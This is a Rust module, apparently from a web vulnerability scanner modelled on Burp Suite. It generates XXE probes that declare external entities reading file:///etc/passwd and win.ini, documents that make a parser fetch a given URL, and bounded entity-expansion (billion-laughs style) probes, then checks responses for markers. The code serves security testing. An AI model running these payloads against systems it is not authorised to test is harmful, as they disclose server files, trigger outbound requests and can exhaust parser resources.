// Split from scan.rs (L5, issue #35). Bodies unchanged; visibility promoted
// to pub where siblings across the split need access.

use super::*;

/// burp.Zge7.ZC: the declaration of the XXE variants. 0 = win.ini, 1 =
/// passwd, and the negative controls 2/3 point at the non-existent `…X` files.
fn xxe_declaration(entity: &str, variant: u8) -> String {
    let target = match variant {
        1 => "file:///etc/passwd",
        2 => "file:///c:/windows/win.iniX",
        3 => "file:///etc/passwdX",
        _ => "file:///c:/windows/win.ini",
    };
    format!("<!ENTITY {entity} SYSTEM \"{target}\">")
}

/// The document type declaration of an XML document.
struct Doctype {
    /// Just after its `>`.
    end: usize,
    /// Just after the `[` of its internal subset, None without one.
    subset: Option<usize>,
}

/// The DOCTYPE of `body`, looked for from `from` (white space, comments and
/// processing instructions may come first). None when there is none or it
/// does not end.
fn find_doctype(body: &str, from: usize) -> Option<Doctype> {
    let past = |at: usize, end: &str| body[at..].find(end).map(|x| at + x + end.len());
    let mut i = from;
    loop {
        let rest = body[i..].trim_start();
        i = body.len() - rest.len();
        if rest.starts_with("<!--") {
            i = past(i + 4, "-->")?;
        } else if rest.starts_with("<?") {
            i = past(i, "?>")?;
        } else if rest.starts_with("<!DOCTYPE") {
            break;
        } else {
            return None;
        }
    }
    let b = body.as_bytes();
    let (mut subset, mut inside) = (None, false);
    i += "<!DOCTYPE".len();
    while i < b.len() {
        match b[i] {
            q @ (b'"' | b'\'') => {
                i += 1 + b[i + 1..].iter().position(|&c| c == q)? + 1;
                continue;
            }
            b'<' if b[i..].starts_with(b"<!--") => {
                i = past(i + 4, "-->")?;
                continue;
            }
            b'<' if b[i..].starts_with(b"<?") => {
                i = past(i, "?>")?;
                continue;
            }
            b'[' if subset.is_none() => {
                subset = Some(i + 1);
                inside = true;
            }
            b']' => inside = false,
            b'>' if !inside => return Some(Doctype { end: i + 1, subset }),
            _ => {}
        }
        i += 1;
    }
    None
}

/// `head`, the start of a document up to an insertion point, with entity
/// `declarations` added: in the DOCTYPE it has, first in its internal subset
/// (a document may have only one DOCTYPE, #1837), else in Burp's own
/// `<!DOCTYPE foo [...]>` at the document position `doc`.
fn declare(head: &str, doc: usize, declarations: &str) -> String {
    match find_doctype(head, doc) {
        Some(Doctype {
            subset: Some(at), ..
        }) => format!("{}{declarations}{}", &head[..at], &head[at..]),
        Some(Doctype { end, subset: None }) => {
            let at = end - 1;
            format!("{} [{declarations}]{}", &head[..at], &head[at..])
        }
        None => format!(
            "{}<!DOCTYPE foo [{declarations} ]>{}",
            &head[..doc],
            &head[doc..]
        ),
    }
}

/// burp.Zmku.ZY: where the DOCTYPE goes. Leading whitespace is skipped, and
/// the XML declaration is stepped over only when the body starts with `<?xml`.
pub fn xml_doc_start(body: &str) -> usize {
    let mut i = body.bytes().take_while(|b| *b <= b' ').count();
    if body[i..].starts_with("<?xml")
        && let Some(end) = body[i..].find("?>")
    {
        i += end + 2;
    }
    i
}

/// burp.Zmku.Zs: element-value insertion points (XML_PARAM) after `from`,
/// at most `max`. A point is the text range of a leaf element
/// (`<a>value</a>`, possibly empty). Attributes (XML_ATTR) are not points
/// (burp.Zge7.ZA skips them).
pub fn xml_value_points(body: &str, from: usize, max: usize) -> Vec<(usize, usize)> {
    let mut out = Vec::new();
    let bytes = body.as_bytes();
    let mut i = from;
    while out.len() < max {
        let Some(lt) = body[i..].find('<').map(|x| x + i) else {
            break;
        };
        let Some(gt) = body[lt..].find('>').map(|x| x + lt) else {
            break;
        };
        let tag = &body[lt + 1..gt];
        let is_start = !tag.starts_with('/')
            && !tag.starts_with('?')
            && !tag.starts_with('!')
            && !tag.ends_with('/');
        if is_start {
            let vs = gt + 1;
            if let Some(next) = body[vs..].find('<').map(|x| x + vs)
                && bytes.get(next + 1) == Some(&b'/')
            {
                out.push((vs, next));
            }
        }
        i = gt + 1;
    }
    out
}

/// burp.Zmku.Zs + Zmku.ZW: the body actually probed and its points. With no
/// element value, Burp inserts `<data></data>` at the DOCTYPE position (here
/// after the DOCTYPE the body has) and uses its empty value.
pub fn xxe_points(body: &str) -> (String, usize, Vec<(usize, usize)>) {
    let doc = xml_doc_start(body);
    let content = find_doctype(body, doc).map_or(doc, |d| d.end);
    let points = xml_value_points(body, content, 10);
    if !points.is_empty() {
        return (body.to_string(), doc, points);
    }
    let base = format!("{}<data></data>{}", &body[..content], &body[content..]);
    (base, doc, vec![(content + 6, content + 6)])
}

/// burp.Zge7.Ze: the declaration at the document position, then the original value
/// (Zsif.ZT0) followed by the entity reference in place of the value range.
pub fn xxe_probe_at(
    base: &str,
    doc: usize,
    point: (usize, usize),
    entity: &str,
    variant: u8,
) -> String {
    let (vs, ve) = point;
    format!(
        "{}{}&{entity};{}",
        declare(&base[..vs], doc, &xxe_declaration(entity, variant)),
        &base[vs..ve],
        &base[ve..]
    )
}

/// How a document makes the parser that reads it fetch a URL.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum XxeFetch {
    /// A parameter entity. Parsers that were told to load no external
    /// entities often load these still.
    Parameter,
    /// An entity used in the first value.
    General,
    /// The external subset of the document type declaration.
    Dtd,
}

/// `body` with `url` as something its parser fetches `how`; `name` is a
/// name the document does not use. None when it has a DOCTYPE of its own,
/// which cannot be given an external subset.
pub fn xxe_fetch_document(body: &str, how: XxeFetch, name: &str, url: &str) -> Option<String> {
    let (base, doc, points) = xxe_points(body);
    let &(vs, ve) = points.first()?;
    let (head, rest) = base.split_at(ve);
    Some(match how {
        XxeFetch::Parameter => {
            let declaration = format!("<!ENTITY % {name} SYSTEM \"{url}\">%{name};");
            format!("{}{}", declare(&base[..vs], doc, &declaration), &base[vs..])
        }
        XxeFetch::General => {
            let declaration = format!("<!ENTITY {name} SYSTEM \"{url}\">");
            format!("{}&{name};{rest}", declare(head, doc, &declaration))
        }
        XxeFetch::Dtd => {
            if find_doctype(&base, doc).is_some() {
                return None;
            }
            let (before, after) = base.split_at(doc);
            format!("{before}<!DOCTYPE foo SYSTEM \"{url}\">{after}")
        }
    })
}

/// burp.Zgij.java:108-150: the declarations whose first entity is the seed
/// and whose following `depth` entities each reference the preceding one
/// twice, so the top reference expands to the seed repeated 2^depth times.
pub fn entity_expansion_declarations(name: &str, seed: &str, depth: usize) -> String {
    let mut decl = format!("<!ENTITY {name}0 \"{seed}\">");
    for d in 1..=depth {
        decl.push_str(&format!(
            "<!ENTITY {name}{d} \"&{name}{prev};&{name}{prev};\">",
            prev = d - 1
        ));
    }
    decl
}

/// The response marker for a successful expansion at `depth`.
pub fn entity_expansion_marker(seed: &str, depth: usize) -> String {
    seed.repeat(1 << depth)
}

/// The Zgij probe: the declarations at the document position and the original value
/// followed by the top entity reference, the xxe_probe_at shape
/// (burp.Zgij.java:66-71: "the insertion also contains &<entity>;").
pub fn expansion_probe_at(
    base: &str,
    doc: usize,
    point: (usize, usize),
    name: &str,
    seed: &str,
    depth: usize,
) -> String {
    let (vs, ve) = point;
    format!(
        "{}{}&{name}{depth};{}",
        declare(
            &base[..vs],
            doc,
            &entity_expansion_declarations(name, seed, depth)
        ),
        &base[vs..ve],
        &base[ve..]
    )
}

/// burp.Zgij.java:38-47,77-105: over the element-value points, depth 2 then
/// the depth-3 confirmation; report the confirming exchange. Bounded: at
/// most two sends per point, no external entities, no timing.
pub fn run_entity_expansion_check<F: FnMut(&str) -> Option<String>>(
    body: &str,
    name: &str,
    seed: &str,
    mut send: F,
) -> Option<(String, String)> {
    let (base, doc, points) = xxe_points(body);
    for point in points {
        let probe = expansion_probe_at(&base, doc, point, name, seed, 2);
        let Some(resp) = send(&probe) else { continue };
        if !resp.contains(&entity_expansion_marker(seed, 2)) {
            continue;
        }
        let confirm = expansion_probe_at(&base, doc, point, name, seed, 3);
        let Some(resp3) = send(&confirm) else {
            continue;
        };
        if !resp3.contains(&entity_expansion_marker(seed, 3)) {
            continue;
        }
        return Some((confirm, resp3));
    }
    None
}

/// burp.Zge7: for each of up to 10 element values, try win.ini then passwd;
/// report the first variant whose markers appear (baseline-suppressed) while
/// its `X` control (variant + 2) shows none.
pub fn run_xxe_check<F: FnMut(&str) -> Option<String>>(
    body: &str,
    baseline: &str,
    entity: &str,
    mut send: F,
) -> Option<FileReadHit> {
    let (base, doc, points) = xxe_points(body);
    for point in points {
        for os in [OS_WINDOWS, OS_UNIX] {
            let probe = xxe_probe_at(&base, doc, point, entity, os);
            let suppressed = file_marker_baseline(baseline, os);
            let Some(resp) = send(&probe) else { continue };
            let markers = file_marker_hits(&resp, os, &suppressed);
            if markers.is_empty() {
                continue;
            }
            let control = xxe_probe_at(&base, doc, point, entity, os + 2);
            let Some(control) = control_answer(&control, &mut send) else {
                continue;
            };
            if !file_marker_hits(&control, os, &suppressed).is_empty() {
                continue;
            }
            let file = if os == OS_WINDOWS {
                "win.ini"
            } else {
                "/etc/passwd"
            };
            return Some(FileReadHit {
                payload: probe,
                file,
                markers,
            });
        }
    }
    None
}
